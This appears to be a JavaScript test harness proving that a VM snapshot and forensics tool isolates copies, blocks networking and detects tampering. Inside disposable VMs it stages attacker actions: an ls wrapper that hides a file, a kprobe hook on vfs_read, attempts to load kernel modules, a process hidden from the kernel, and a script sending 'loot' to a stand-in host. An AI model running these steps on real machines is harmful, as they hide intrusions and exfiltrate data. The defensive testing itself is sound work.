// rewind prove: shows, on real machines, that copies of one moment are the same, separate, shut in, and leave nothing behind.
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { randomBytes } from "node:crypto";
import { checkpoints } from "./guard.mjs";
import { sleep } from "./cluster.mjs";
import { compare, look } from "./disk.mjs";
import { search } from "./memory.mjs";
import { checkKernel, checkPrograms, shapeOf } from "./kernel.mjs";
import { tool } from "./service.mjs";
import { blind } from "./shape.mjs";
const PROGRAM = readFileSync(new URL("../inside/prove.py", import.meta.url), "utf8");
/** Nothing here may wait for ever: what takes far too long is told by name, and the proof goes on to clear up. */
const within = (work, what, seconds = 90) => { let late; return Promise.race([work, new Promise((_, no) => { late = setTimeout(() => no(new Error(`${what} did not end in ${seconds} s`)), seconds * 1000); })]).finally(() => clearTimeout(late)); };
// Hooks a function the way a rootkit can without a module: the kernel itself then writes over the function's code.
const HOOK = "mkdir -p /run/t && mount -t tracefs t /run/t && echo 'p:rw/x vfs_read' >> /run/t/kprobe_events && echo 1 > /run/t/events/rw/x/enable";
// init_module (175) and kexec_load (246) as root, and the two locks written to.
const DOORS = `import ctypes, errno
c = ctypes.CDLL(None, use_errno=True); said = []
for call in ((175, None, 0, b""), (246, 0, 0, None, 0)): said.append("shut" if c.syscall(*call) == -1 and ctypes.get_errno() == errno.EPERM else "open")
for lock in ("modules_disabled", "kexec_load_disabled"):
    try: open("/proc/sys/kernel/" + lock, "w").write("0")
    except OSError: pass
    said.append("shut" if open("/proc/sys/kernel/" + lock).read().strip() == "1" else "open")
print(*said)`;
const middle = (a) => Math.round(a.toSorted((x, y) => x - y)[Math.floor(a.length / 2)]);

export async function prove({ cluster, directory, copies = 5, saves = 100, say = console.log, patience = 20000, disk: read = look, compare: differ = compare, memory: recall = search }) {
  const { client } = cluster, rows = [], ours = { machine: new Set(), point: new Set(), network: new Set(), disk: new Set() }, open = new Map(), points = [];
  const check = (what, ok, detail = "") => { rows.push({ what, ok: Boolean(ok), detail }); say(`  ${ok ? "PASS" : "FAIL"}  ${what}${detail ? `: ${detail}` : ""}`); return ok; };
  const clock = async (f) => { const t = performance.now(), r = await f(); return [r, performance.now() - t]; };
  const room = await cluster.room(); say(`${room.words}.${room.low ? " That is low." : ""}`); if (!room.left) throw new Error("There is no room for the proof. ./rewind fresh removes the saves of all attacks so far.");
  const start = await cluster.start(), taps = checkpoints(), run = String(Date.now()); let n = 0;

  const keep = async ({ machine, guard }) => {
    open.set(machine.id, { machine, guard }); ours.machine.add(machine.id);
    for (const d of (await client.machine.get(machine)).devices ?? []) d.kind === "net" ? ours.network.add(d.network) : ours.disk.add(d.disk);
    const tried = []; guard?.tell((t) => tried.push(t)); return { machine, guard, tried };
  };
  const copy = async (point) => keep(await within(cluster.copy(point, "prove"), "opening a copy"));
  const bare = async (point, network) => keep({ machine: await cluster.unguarded(point, network) });
  const drop = async (c) => { open.delete(c.machine.id); await within(cluster.remove(c.machine, c.guard), "removing a copy"); };
  const save = async (c) => { const p = await within(cluster.save(c.machine, { attacker: `prove-${run}`, moment: String(++n) }), "a save"); points.push(p); ours.point.add(p.id); for (const d of Object.values(p.disks ?? {})) ours.disk.add(d); return p; };
  const inside = async (c, ...words) => { const r = await within(cluster.run(c.machine, ["python3", "-c", PROGRAM, ...words]), "asking a copy"); try { return JSON.parse(r.out); } catch { throw new Error(`no answer from inside a copy: ${(r.err || r.out).trim().split("\n").at(-1)}`); } };
  const sh = async (c, line) => (await within(cluster.run(c.machine, ["sh", "-c", line]), "a command in a copy")).out.trim();
  const address = async (c) => (await client.machine.net(c.machine, "main")).ip;

  try {
    say(`\n1. ${copies} copies of one moment, all running at once`);
    const first = await copy(start), program = await cluster.launch(first.machine, ["python3", "-u", "-c", PROGRAM, "stay"], { keep: true, as: "prove" });
    program.exit?.catch(() => {});
    let was; for (let i = 0; !was; i++) try { was = await inside(first, "ask"); } catch (e) { if (i > 40) throw e; await sleep(250); }
    const moment = await save(first), all = [], took = [];
    for (let i = 0; i < copies; i++) { const [c, ms] = await clock(() => copy(moment)); all.push(c); took.push(ms); }
    const now = await Promise.all(all.map((c) => inside(c, "ask")));
    check("the same program goes on in every copy, with the same process number", now.every((x) => x.pid === was.pid), `process ${was.pid}, ${middle(took)} ms a copy`);
    check("each has the secret that was only ever in its memory", now.every((x) => x.secret === was.secret));
    check("each still holds open a file that was already deleted", now.every((x) => x.file === was.file && x.file.includes(was.secret)));

    const asked = { cluster, from: start, to: moment, watch: (kind, id) => ours[kind].add(id) }, held = await recall({ ...asked, word: was.secret }), none = await recall({ ...asked, word: randomBytes(12).toString("hex") });
    const holder = held.programs.find((p) => p.pid === was.pid);
    check("a search of the save's memory finds the program that holds that secret", holder?.since && holder.found > 0 && holder.holds.some((h) => h.includes(was.secret)), `${Math.round(held.looked / 1048576)} MiB in ${held.ms} ms`);
    if (await cluster.serviced) check("it was virtax's own guest service that looked, not a file we put there", held.by === "service" && none.by === "service");
    check("and what was in its deleted file", holder?.open.some((o) => o.path === "/tmp/gone" && o.text === was.file));
    check("and finds a word that is not there in no program", !none.programs.some((p) => p.found));

    say("\n2. A change in one is in no other");
    await Promise.all(all.map(async (c, i) => { await inside(c, "ask", "say", `copy ${i}`); await sh(c, `echo ${i} > /root/mine${i === 0 ? "; rm /srv/payments/customers.csv" : ""}`); }));
    const memory = await Promise.all(all.map((c) => inside(c, "ask"))), LOOK = "cat /root/mine 2>/dev/null; test -e /srv/payments/customers.csv && echo customers";
    const disk = await Promise.all(all.map((c) => sh(c, LOOK)));
    check("memory: each copy has its own change and no other's", memory.every((x, i) => x.note === `copy ${i}`));
    check("disk: a file deleted in the first copy is still in the rest", disk.every((x, i) => x === (i === 0 ? "0" : `${i}\ncustomers`)));
    const again = await copy(moment), [m, d, o] = [await inside(again, "ask"), await sh(again, LOOK), await inside(first, "ask")];
    check("the save itself did not change, nor did the machine it came from", m.note === "as saved" && d === "customers" && o.note === "as saved");
    await drop(again);
    const own = { cluster, watch: (kind, id) => ours[kind].add(id) }, early = await client.disk.copy(moment.disks.boot, { labels: { app: "rewind", role: "prove" } }, { wait: true }); ours.disk.add(early.id);
    try {
      await sh(first, "echo later > /root/after-the-save; sync"); const later = await save(first), clean = await copy(moment);
      const same = await differ({ ...own, clean: clean.machine, disks: [early, moment.disks.boot] }), moved = await differ({ ...own, clean: clean.machine, disks: [moment.disks.boot, later.disks.boot] });
      check("two copies of the save's disk, one from before the machine wrote on and one from after, are the same", same.files > 0 && !same.added.length && !same.changed.length && !same.removed.length, `${same.files} files compared`);
      check("the disk of the next save has what was written", moved.added.some((f) => f.path === "/root/after-the-save" && f.text === "later\n")); await drop(clean);
    } finally { await client.disk.remove(early).catch(() => {}); }

    say("\n3. No way out, and no way to each other");
    const shared = await client.network.create({ name: "rewind-net", labels: { app: "rewind", role: "prove" } }); ours.network.add(shared.id);
    const [p, q] = [await bare(moment, shared), await bare(moment, shared)], alone = await bare(moment);
    const there = `${await address(q)}:7777`, two = `${await address(all[1])}:7777`, net = ["1.1.1.1:443", "example.com"];
    const known = (await inside(p, "reach", there))[there], control = known === `open ${was.secret}`;
    check("the test itself works: two machines put on ONE network do reach each other", control, known);
    const r = await inside(alone, "reach", there, ...net), shut = (x) => x.startsWith("blocked");
    check("virtax alone: a copy on its own network cannot reach them", control && shut(r[there]), r[there]);
    check("virtax alone: nor the internet, nor look up a name", net.every((t) => shut(r[t])));
    const doors = await Promise.all(all.map(async (c) => `${await address(c)}:7777`));
    const knocked = await Promise.all(all.map((c, i) => inside(c, "reach", ...doors.filter((_, j) => j !== i))));
    check(`all ${copies} copies try each other, every way round`, copies > 1 && knocked.every((k) => Object.keys(k).length === copies - 1 && Object.values(k).every(shut)), `${copies * (copies - 1)} tries, none got through`);
    if (cluster.guarded) {
      const g = await inside(all[0], "reach", there, two, ...net); await sleep(500);
      const told = (host, port) => all[0].tried.some((t) => (t.to === host && t.port === port) || t.name === host);
      check("with our guard: a copy cannot reach another copy, an outsider, or the internet", Object.values(g).every(shut));
      check("and the guard told of each try", [there, two, net[0]].every((t) => told(t.split(":")[0], Number(t.split(":")[1]))) && told("example.com"), `${all[0].tried.length} tries told`);
    }
    for (const c of [p, q, alone, ...all.splice(1)]) await drop(c);

    say("\n4. A save that goes wrong");
    const doomed = await copy(moment), cut = save(doomed).then(() => "finished first", (e) => `refused: ${e.message}`);
    await client.machine.stop(doomed.machine, { force: true, wait: true }).catch(() => {});
    const how = await cut, late = await save(doomed).then(() => "", (e) => e.message || "refused");
    const half = (await client.point.list()).filter((x) => x.of === doomed.machine.id && !x.ready);
    check("a machine switched off during a save leaves a whole save or none", half.length === 0, how);
    check("a save of a machine that is off is refused, not faked", late !== "", late);
    await drop(doomed);

    say(`\n5. ${saves} saves of one machine, past virtax's 64 layers of memory`);
    const long = all[0], kept = [], ms = [], missed = [];
    for (let i = 1; i <= saves; i++) {
      await inside(long, "ask", "say", `step ${i}`);
      try { const [s, t] = await clock(() => save(long)); kept.push([i, s]); ms.push(t); } catch (e) { missed.push(`${i}: ${e.message}`); }
    }
    check(`${saves} saves in a row`, missed.length === 0, missed.length ? `${missed.length} refused, first ${missed[0]}` : `first ten ${middle(ms.slice(0, 10))} ms, last ten ${middle(ms.slice(-10))} ms, slowest ${Math.round(Math.max(...ms))} ms`);
    say("  Opening an old, a middle and the newest of them again..."); let right = 0; const picks = [...new Set([0, Math.floor(kept.length / 2), kept.length - 1])].map((i) => kept[i]).filter(Boolean);
    for (const [i, s] of picks) { const c = await copy(s); if ((await inside(c, "ask")).note === `step ${i}`) right++; await drop(c); }
    check("old, middle and newest open as they were", picks.length > 0 && right === picks.length, picks.map(([i]) => i).join(", "));

    say("\n6. An attacker who hides a file, against the saved disk read from outside");
    say("  Hiding a file and reading the disk. This takes about ten seconds..."); const liar = await copy(moment);
    await sh(liar, `echo stolen > /root/kept-secret.txt; mv /usr/bin/ls /usr/bin/ls.real; printf '#!/bin/sh\\n/usr/bin/ls.real "$@" | grep -v -e kept-secret -e ls.real\\n' > /usr/bin/ls; chmod 755 /usr/bin/ls`);
    const claims = await sh(liar, "ls -A /root"), lied = await save(liar); await drop(liar);
    check("on the attacker's computer, the file is not listed", claims !== "" && !claims.includes("kept-secret"), claims.replace(/\n/g, " "));
    const told = await within(read({ cluster, from: moment, to: lied, watch: (kind, id) => ours[kind].add(id) }), "reading the saved disk", 180), found = told.added.find((f) => f.path === "/root/kept-secret.txt");
    check("a clean machine finds it on the saved disk, with what it says", found?.text === "stolen\n", `${told.files} files read, ${(told.ms / 1000).toFixed(1)} s in all`);
    check("it is marked as hidden, and the changed ls is found too", told.hidden.includes("/root/kept-secret.txt") && told.changed.some((f) => f.path === "/usr/bin/ls"), told.unasked ?? `hidden: ${told.hidden.join(", ")}`);
    check("nothing the attacker left alone is reported", !told.removed.includes("/srv/payments/customers.csv") && ![...told.added, ...told.changed].some((f) => f.path.startsWith("/srv/")));

    if (cluster.guarded) {
      say("\n7. A program that tries to get out, saved as it tries");
      const thief = await copy(start), loot = `loot-${randomBytes(9).toString("hex")}`, line = `import socket,sys\ns=sys.stdin.read()\ntry: socket.create_connection(("203.0.113.80",80),timeout=4)\nexcept OSError: pass`;
      const tried = new Promise((ok) => thief.guard.tell((t) => ok([t, performance.now()]))); await cluster.client.machine.fs.write(thief.machine, "/tmp/send.py", new TextEncoder().encode(line), { user: "root" });
      await sh(thief, `echo ${loot} > /tmp/loot; setsid python3 /tmp/send.py </tmp/loot >/dev/null 2>&1 &`); const [t, since] = await within(tried, "its try to get out", 30);
      const act = await cluster.caught(thief.machine, { attacker: "prove", moment: "act" }, since); points.push(act.point); ours.point.add(act.point.id); for (const d of Object.values(act.point.disks ?? {})) ours.disk.add(d);
      await sleep(6000); const later = await save(thief); await drop(thief); const spot = { cluster, from: start, watch: (kind, id) => ours[kind].add(id), word: loot };
      const inAct = await within(recall({ ...spot, to: act.point }), "searching the moment", 120), after = await within(recall({ ...spot, to: later }), "searching the moment after", 120), one = inAct.programs.find((p) => p.found && p.command.startsWith("python3 /tmp/send.py"));
      check("the machine stood still and was saved while the program still tried", Boolean(one), `${t.to}, port ${t.port}: held ${act.behind} ms after the guard told of it`);
      check("what it was about to send is in its memory", Boolean(one?.holds.some((h) => h.includes(loot))), one ? one.command : "not found");
      check("a save made after it had ended holds no such program", !after.programs.some((p) => p.command.includes("send.py")));

      say("\n8. An attacker who changes the kernel, compared from this server");
      const bad = await copy(start), look = (c) => checkKernel({ cluster, copy: c, from: start, watch: (kind, id) => ours[kind].add(id) }), size = (k) => (k.unread ? k.unread : `${Math.round(k.bytes / 1e6)} MB compared in ${k.ms} ms`);
      const clean = await look(bad); check("an untouched copy has the kernel of the first save, to the last byte", clean.same, size(clean));
      const ask = async (c) => JSON.parse((await tool(cluster, c.machine, "memory", "\n")).out).programs, bare = async (c) => checkPrograms({ cluster, copy: c, from: start, all: await ask(c), again: () => ask(c) });
      const open = await within(bare(bad), "reading its bare memory", 120); check("its bare memory, read from here, shows the programs its kernel tells of, and no other", !open.unread && open.count > 0 && !open.hidden.length, open.unread ?? `${open.count} programs, in ${Math.round(open.looked / 1048576)} MiB and ${open.ms} ms${open.hidden.length ? `, and not told: ${open.hidden.map((p) => p.command).join(", ")}` : ""}`);
      if (!open.unread) {
        const quiet = await copy(start); const pid = await sh(quiet, "cp /usr/bin/sleep /tmp/.kept; setsid /tmp/.kept 98765 </dev/null >/dev/null 2>&1 & echo $!; sleep .5; rm /tmp/.kept");
        await blind(cluster, quiet, await shapeOf(start), pid); const told = (await ask(quiet)).some((p) => String(p.pid) === pid), core = await look(quiet), found = await within(bare(quiet), "finding what its kernel hides", 120); await drop(quiet);
        check("a kernel made to forget a program, with its code left as it was, no longer tells of it", !told && core.same === true, core.unread ?? `process ${pid}, and the kernel's code is the same`);
        check("the program is found all the same, in the bare memory", found.hidden?.length === 1 && found.hidden[0].command.includes("98765") && found.hidden[0].gone, found.unread ?? (found.hidden.map((p) => `${p.command}${p.gone ? ", its file deleted" : ""}`).join("; ") || "not found"));
      }
      const shut = await cluster.run(bad.machine, ["python3", "-c", DOORS]); check("root can load no kernel module, start no other kernel, and undo neither", shut.out.trim() === "shut shut shut shut", (shut.out || shut.err).trim().split("\n").at(-1));
      const hook = await cluster.run(bad.machine, ["sh", "-c", HOOK]), hooked = await save(bad); await drop(bad); const again = await copy(hooked), seen = await look(again); await drop(again);
      check("one that hooked a function of its kernel is found out, from its save, and the function named", hook.code === 0 && seen.same === false && seen.names.includes("vfs_read"), seen.unread ?? (hook.code ? hook.err.trim() : `${seen.count} places: ${seen.names.slice(0, 4).join(", ")}...`));
    }
  } catch (e) { check("all steps ran", false, e.message); }

  say(`\n${cluster.guarded ? 9 : 7}. What is left behind`);
  say(`  Removing ${points.length} saves and all else...`);
  for (const c of [...open.values()]) await within(cluster.remove(c.machine, c.guard), "removing a copy").catch((e) => say(`  ${e.message}`));
  for (const p of points) await within(client.point.remove(p), "removing a save").catch((e) => say(`  ${e.message}`));
  let left; for (const from = performance.now(); ; await sleep(250)) {
    left = []; for (const kind of Object.keys(ours)) for (const x of await client[kind].list()) if (ours[kind].has(x.id)) left.push(`${kind} ${x.id}`);
    left.push(...[...checkpoints()].filter((t) => !taps.has(t)).map((t) => `checkpoint ${t}`));
    if (!left.length || performance.now() - from > patience) break;
  }
  const made = Object.entries(ours).map(([k, v]) => `${v.size} ${k}s`).join(", ");
  check("nothing", left.length === 0, left.length ? left.slice(0, 5).join(", ") : `made and removed ${made}`);

  const bad = rows.filter((x) => !x.ok).length, cell = (x) => String(x).replace(/\|/g, "\\|").replace(/\s+/g, " ");
  mkdirSync(directory, { recursive: true, mode: 0o700 });
  const file = join(directory, "proof.md");
  writeFileSync(file, `| | | |\n| --- | --- | --- |\n${rows.map((x) => `| ${x.ok ? "PASS" : "FAIL"} | ${cell(x.what)} | ${cell(x.detail)} |`).join("\n")}\n`);
  if (bad) say(`\nWhat did not pass:\n${rows.filter((x) => !x.ok).map((x) => `  ${x.what}${x.detail ? `: ${x.detail}` : ""}`).join("\n")}`);
  say(`\n${rows.length - bad} of ${rows.length} passed. Kept in ${file}`);
  return { rows, bad };
}
